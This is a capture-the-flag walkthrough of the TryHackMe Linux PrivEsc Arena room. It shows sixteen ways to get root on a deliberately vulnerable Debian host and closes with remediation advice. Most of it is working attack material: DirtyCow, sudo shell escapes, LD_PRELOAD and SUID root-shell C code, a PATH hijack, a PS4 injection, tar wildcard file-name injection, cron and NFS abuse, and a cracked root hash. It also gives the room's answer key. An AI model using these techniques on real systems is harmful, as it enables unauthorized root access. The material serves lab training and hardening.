# TryHackMe — Linux PrivEsc Arena

> [!NOTE]
> **Key Takeaway**
>
> Working through Sagi Shahar's `lpeworkshop` / The Cyber Mentor's **Linux PrivEsc Arena** on a vulnerable Debian host (`10.144.142.228`), we escalated from the low-privileged `TCM` account to `root` across **16 distinct techniques**: kernel exploitation (DirtyCow), plaintext credentials, readable `/etc/shadow`, exposed root SSH key, `sudo` shell escapes, `sudo apache2` hash leak, `LD_PRELOAD`, SUID shared-object injection, Nginx logrotate symlink exploit (`CVE-2016-1247`), SUID `PATH` and `SHELLOPTS`/`PS4` injection, `cap_setuid` on `python2.6`, three cron misconfigurations (`PATH`, `tar` wildcard, writable script), and NFS `no_root_squash`.

---

## Lab Environment & Initial Access

- **Target:** `10.144.142.228` (`debian`, Linux `2.6.32-5-amd64`)
- **Initial Credentials:** `TCM` / `Hacker123`
- **Local Tools Directory:** `/home/user/tools`

Modern OpenSSH disables legacy `ssh-rsa` host keys by default, so connecting to the older target required enabling `ssh-rsa` explicitly:

```bash
ssh -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa TCM@10.144.142.228
```

```mermaid
flowchart LR
    A["Low-Priv SSH<br/>(TCM@debian)"] --> B["Kernel Exploit<br/>(DirtyCow)"]
    A --> C["Creds & Files<br/>(ovpn, irssi, shadow, id_rsa)"]
    A --> D["Sudo Abuse<br/>(GTFOBins, apache2, LD_PRELOAD)"]
    A --> E["SUID & Caps<br/>(suid-so, suid-env/2, python2.6)"]
    A --> F["Cron & NFS<br/>(PATH, tar wildcard, overwrite, no_root_squash)"]
```

---

## Attack Walkthrough

### 1. Kernel Exploit — DirtyCow (`CVE-2016-5195`)

Running `/home/user/tools/linux-exploit-suggester/linux-exploit-suggester.sh` flags the `2.6.32` kernel as vulnerable to **DirtyCow**. We compile and execute `c0w.c`, which overwrites `/usr/bin/passwd` (backing it up to `/tmp/bak`) to spawn a root shell when `passwd` is executed:

```bash
gcc -pthread /home/user/tools/dirtycow/c0w.c -o c0w
./c0w
# Wait 1-2 minutes for the race condition to complete
passwd
id
```

![lpa-01-dirtycow-c0w](../assets/lpa-01-dirtycow-c0w.jpg)

---

### 2. Stored Passwords (OpenVPN & Irssi)

Inspecting `/home/user/myvpn.ovpn` reveals an `auth-user-pass` directive pointing to `/etc/openvpn/auth.txt`:

```bash
cat /home/user/myvpn.ovpn
cat /etc/openvpn/auth.txt
cat /home/user/.irssi/config | grep -i passw
```

![lpa-02-myvpn-ovpn](../assets/lpa-02-myvpn-ovpn.png)

![lpa-03-openvpn-auth](../assets/lpa-03-openvpn-auth.png)

![lpa-04-irssi-config](../assets/lpa-04-irssi-config.png)

- **OpenVPN user:** `user`
- **Password found (OpenVPN & Irssi):** `password321`

---

### 3. Bash History Credentials

Searching `~/.bash_history` for password-related commands exposes a plaintext MySQL root login:

```bash
cat ~/.bash_history | grep -i passw
```

![lpa-05-bash-history](../assets/lpa-05-bash-history.png)

- **Service:** `mysql`
- **User:** `root`
- **Password:** `password123`

---

### 4. Weak File Permissions — World-Readable `/etc/shadow`

Checking permissions on `/etc/shadow` reveals `-rw-rw-r--`, allowing any local user to read password hashes:

```bash
ls -la /etc/shadow
cat /etc/passwd
cat /etc/shadow
```

![lpa-06-etc-shadow-perms](../assets/lpa-06-etc-shadow-perms.png)

![lpa-07-etc-shadow-cat](../assets/lpa-07-etc-shadow-cat.jpg)

![lpa-08-etc-passwd-cat](../assets/lpa-08-etc-passwd-cat.jpg)

On the attacker machine, we combine the two files with `unshadow` and crack the `sha512crypt` (`-m 1800`) hash with `hashcat`:

```bash
unshadow passwd.txt shadow.txt > unshadowed.txt
hashcat -m 1800 unshadowed.txt /usr/share/wordlists/rockyou.txt.gz -O
```

> [!TIP]
> **Token Length Warnings**
>
> Non-hash system entries (`*` / `!`) in `unshadowed.txt` trigger `Token length exception` lines in `hashcat`. Hashcat automatically skips those lines and cracks the remaining valid `$6$` hashes—recovering **`password123`** for `root`.

![lpa-09-hashcat-cracked](../assets/lpa-09-hashcat-cracked.jpg)

---

### 5. Exposed Root SSH Private Key

Searching the filesystem for SSH key files uncovers a readable `id_rsa` inside `/backups/supersecretkeys/`:

```bash
find / -name authorized_keys 2> /dev/null
find / -name id_rsa 2> /dev/null
```

![lpa-10-find-id-rsa](../assets/lpa-10-find-id-rsa.png)

Copying the key to the attacker VM (omitted here to avoid publishing private key material), restricting permissions with `chmod 400 id_rsa`, and connecting via SSH yields an immediate root shell:

```bash
chmod 400 id_rsa
ssh -i id_rsa -o HostKeyAlgorithms=+ssh-rsa root@10.144.142.228
```

![lpa-11-ssh-root-key](../assets/lpa-11-ssh-root-key.jpg)

---

### 6. Sudo Shell Escapes (GTFOBins)

`sudo -l` reveals that `TCM` can run several binaries as `root` with `NOPASSWD`, including `find`, `awk`, `nmap`, and `vim`:

```bash
# find
sudo find /bin -name nano -exec /bin/sh \;

# awk
sudo awk 'BEGIN {system("/bin/sh")}'

# nmap (older Nmap 5.00 supports custom NSE scripts)
echo "os.execute('/bin/sh')" > shell.nse && sudo nmap --script=shell.nse

# vim
sudo vim -c '!sh'
```

![lpa-12-sudo-find](../assets/lpa-12-sudo-find.jpg)

![lpa-13-sudo-awk](../assets/lpa-13-sudo-awk.png)

![lpa-14-sudo-nmap](../assets/lpa-14-sudo-nmap.png)

![lpa-15-sudo-vim](../assets/lpa-15-sudo-vim.png)

---

### 7. Sudo Misconfiguration — Reading `/etc/shadow` with `apache2`

When `apache2` is run with `-f /etc/shadow`, it tries to parse line 1 as a configuration directive and prints the `root` hash verbatim in its syntax error:

```bash
sudo apache2 -f /etc/shadow
```

![lpa-16-sudo-apache2-shadow](../assets/lpa-16-sudo-apache2-shadow.jpg)

On the attacker VM, we save the leaked line to `hash.txt` and crack it with John the Ripper:

```bash
echo 'root:$6$Tb/euwmK$OXA.dwMeOAcopwBl68boTG5zi65wIHsc84OWAIye5VITLLtVlaXvRDJXET..it8r.jbrlpfZeMdwD3B0fGxJI0:17298:0:99999:7:::' > hash.txt
john --wordlist=/usr/share/wordlists/nmap.lst hash.txt
```

![lpa-17-john-cracked](../assets/lpa-17-john-cracked.jpg)

Recovered password: **`password123`** (`root`).

---

### 8. Sudo Environment Variable — `LD_PRELOAD`

`sudo -l` also shows `env_keep+=LD_PRELOAD`. We compile a shared object with an `_init()` constructor that clears `LD_PRELOAD`, sets UID/GID to `0`, and spawns `/bin/bash`:

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

![lpa-19-ld-preload-c](../assets/lpa-19-ld-preload-c.png)

```bash
gcc -fPIC -shared -o /tmp/x.so x.c -nostartfiles
sudo LD_PRELOAD=/tmp/x.so apache2
id
```

![lpa-18-sudo-ld-preload](../assets/lpa-18-sudo-ld-preload.jpg)

---

### 9. SUID Shared Object Injection (`suid-so`)

Enumerating SUID binaries and tracing `/usr/local/bin/suid-so` with `strace` shows it attempts to open `/home/user/.config/libcalc.so` (missing file inside a writable directory):

```bash
find / -type f -perm -04000 -ls 2>/dev/null
strace /usr/local/bin/suid-so 2>&1 | grep -i -E "open|access|no such file"
```

![lpa-20-suid-so-strace](../assets/lpa-20-suid-so-strace.jpg)

We create `/home/user/.config/libcalc.c`, compile it as a shared library, and execute `/usr/local/bin/suid-so`:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject() {
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

![lpa-21-libcalc-c](../assets/lpa-21-libcalc-c.png)

```bash
mkdir -p /home/user/.config
gcc -shared -o /home/user/.config/libcalc.so -fPIC /home/user/.config/libcalc.c
/usr/local/bin/suid-so
id
```

![lpa-22-suid-so-root](../assets/lpa-22-suid-so-root.png)

---

### 10. Vulnerable Service — Nginx Log Symlink (`CVE-2016-1247`)

Nginx versions below `1.6.2-5+deb8u3` on Debian allow `www-data` to replace `/var/log/nginx/error.log` with a symlink to `/etc/ld.so.preload`. When `logrotate` sends `-USR1` to Nginx, the root-owned file is created with `www-data` ownership, letting the exploit inject `/tmp/privesclib.so` and abuse the SUID `sudo` binary to spawn `/tmp/nginxrootsh`:

```bash
# Terminal 1 (as www-data)
su root
su -l www-data
/home/user/tools/nginx/nginxed-root.sh /var/log/nginx/error.log
```

![lpa-23-nginxed-poc](../assets/lpa-23-nginxed-poc.jpg)

```bash
# Terminal 2 (simulating daily logrotate as root)
invoke-rc.d nginx rotate >/dev/null 2>&1
```

![lpa-24-nginx-rotate](../assets/lpa-24-nginx-rotate.png)

![lpa-25-nginx-root](../assets/lpa-25-nginx-root.jpg)

- **CVE:** `CVE-2016-1247`
- **SUID binary assisting the attack:** `sudo`

---

### 11. SUID Binary — Relative `PATH` Hijack (`suid-env`)

Running `strings` on `/usr/local/bin/suid-env` shows the last line is `service apache2 start` (relative path, not `/usr/sbin/service`):

```bash
strings /usr/local/bin/suid-env
```

![lpa-26-suid-env-strings](../assets/lpa-26-suid-env-strings.jpg)

Creating a malicious `/tmp/service` binary and prepending `/tmp` to `PATH` hijacks the call:

```bash
echo 'int main() { setgid(0); setuid(0); system("/bin/bash"); return 0; }' > /tmp/service.c
gcc /tmp/service.c -o /tmp/service
export PATH=/tmp:$PATH
/usr/local/bin/suid-env
id
```

![lpa-27-suid-env-root](../assets/lpa-27-suid-env-root.jpg)

---

### 12. SUID Binary — `SHELLOPTS` / `PS4` Injection (`suid-env2`)

`strings /usr/local/bin/suid-env2` uses an absolute path: `/usr/sbin/service apache2 start`.

![lpa-28-suid-env2-strings](../assets/lpa-28-suid-env2-strings.png)

Because `service` is a shell script and older Bash versions (`< 4.4`) honor `SHELLOPTS=xtrace` and `PS4` even in privileged contexts, we inject a command substitution inside `PS4`:

```bash
env -i SHELLOPTS=xtrace PS4='$(cp /bin/bash /tmp && chown root.root /tmp/bash && chmod +s /tmp/bash)' /bin/sh -c '/usr/local/bin/suid-env2; set +x; /tmp/bash -p'
whoami
```

![lpa-29-suid-env2-root](../assets/lpa-29-suid-env2-root.jpg)

---

### 13. Linux Capabilities (`cap_setuid+ep`)

Scanning for file capabilities reveals `/usr/bin/python2.6` has `cap_setuid+ep`, letting any user call `os.setuid(0)`:

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.6 -c 'import os; os.setuid(0); os.system("/bin/bash")'
whoami
```

![lpa-30-cap-python26](../assets/lpa-30-cap-python26.png)

---

### 14. Cron Job — `PATH` Override

Inspecting `/etc/crontab` shows `PATH=/home/user:...` and a root cron job running `overwrite.sh` without a full path:

```bash
cat /etc/crontab
```

![lpa-31-crontab](../assets/lpa-31-crontab.jpg)

Placing an executable `/home/user/overwrite.sh` that copies `/bin/bash` to `/tmp/bash` and sets the SUID bit escalates to root within one minute:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
chmod +x /home/user/overwrite.sh
# Wait 1 minute
/tmp/bash -p
id
```

![lpa-32-cron-path-root](../assets/lpa-32-cron-path-root.png)

---

### 15. Cron Job — Wildcard Injection (`tar`)

`/usr/local/bin/compress.sh` runs `tar czf /tmp/backup.tar.gz *` inside `/home/user` every minute as `root`. Creating filenames that `tar` parses as `--checkpoint` flags triggers arbitrary command execution:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/runme.sh
touch /home/user/--checkpoint=1
touch /home/user/--checkpoint-action=exec=sh\ runme.sh
# Wait 1 minute
/tmp/bash -p
id
```

![lpa-33-cron-wildcard-tar](../assets/lpa-33-cron-wildcard-tar.jpg)

---

### 16. Cron Job — World-Writable Script (`overwrite.sh`)

Checking `/usr/local/bin/overwrite.sh` shows `-rwxr--rw-` permissions—world-writable by any user. Appending the SUID bash payload executes as `root` on the next cron tick:

```bash
ls -l /usr/local/bin/overwrite.sh
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' >> /usr/local/bin/overwrite.sh
# Wait 1 minute
/tmp/bash -p
id
```

![lpa-34-cron-overwrite](../assets/lpa-34-cron-overwrite.jpg)

---

### 17. NFS Misconfiguration (`no_root_squash`)

On the target, `/etc/exports` exposes `/tmp` with `no_root_squash`. On the attacker VM, we confirm the export with `showmount -e`, mount it using NFSv3 (since `vers=2` was rejected by the modern client), compile a SUID root-shell binary as local `root`, and set `+s`:

```bash
showmount -e 10.144.142.228
```

![lpa-35-nfs-showmount](../assets/lpa-35-nfs-showmount.png)

```bash
mkdir /tmp/1
sudo mount -o rw,vers=3 10.144.142.228:/tmp /tmp/1
echo '#include <unistd.h>
#include <stdlib.h>
int main() { setgid(0); setuid(0); system("/bin/bash"); return 0; }' > /tmp/1/x.c
gcc /tmp/1/x.c -o /tmp/1/x
chmod +s /tmp/1/x
```

![lpa-36-nfs-mount](../assets/lpa-36-nfs-mount.jpg)

![lpa-37-nfs-xc](../assets/lpa-37-nfs-xc.png)

![lpa-38-nfs-gcc](../assets/lpa-38-nfs-gcc.png)

![lpa-39-nfs-chmod-suid](../assets/lpa-39-nfs-chmod-suid.png)

Back on the target VM as `TCM`, running `/tmp/x` drops into a root shell.

---

## Room Q&A Summary

| Question | Answer |
|---|---|
| OpenVPN password found | `password321` |
| OpenVPN exposed user | `user` |
| Bash history service | `mysql` |
| Bash history user | `root` |
| Bash history password | `password123` |
| `/etc/shadow` permissions | `-rw-rw-r--` |
| Discovered SSH key path | `/backups/supersecretkeys/id_rsa` |
| Nginx CVE | `CVE-2016-1247` |
| SUID binary assisting Nginx exploit | `sudo` |
| Last line of `strings /usr/local/bin/suid-env` | `service apache2 start` |
| Last line of `strings /usr/local/bin/suid-env2` | `/usr/sbin/service apache2 start` |

---

## Remediation Highlights

- **Patch the kernel & services:** Upgrade Linux kernel past DirtyCow (`CVE-2016-5195`), Nginx past `1.6.2-5+deb8u3` (`CVE-2016-1247`), and Bash past `4.4`.
- **Enforce strict permissions:** `/etc/shadow` must be `0640 root:shadow`; cron scripts must be owned by `root` and non-world-writable; private SSH keys must be `0600`.
- **Harden `sudo`:** Remove unnecessary `NOPASSWD` entries, never keep `LD_PRELOAD` in `env_keep`, and disallow shell-escaping binaries (check GTFOBins).
- **Use absolute paths & avoid wildcards:** Always specify full paths in SUID binaries and crontabs, and pass `--` before `*` (or avoid wildcards) in `tar` backup scripts.
- **Drop dangerous capabilities & NFS options:** Audit `getcap -r /` for `cap_setuid` and never export writable directories with `no_root_squash`.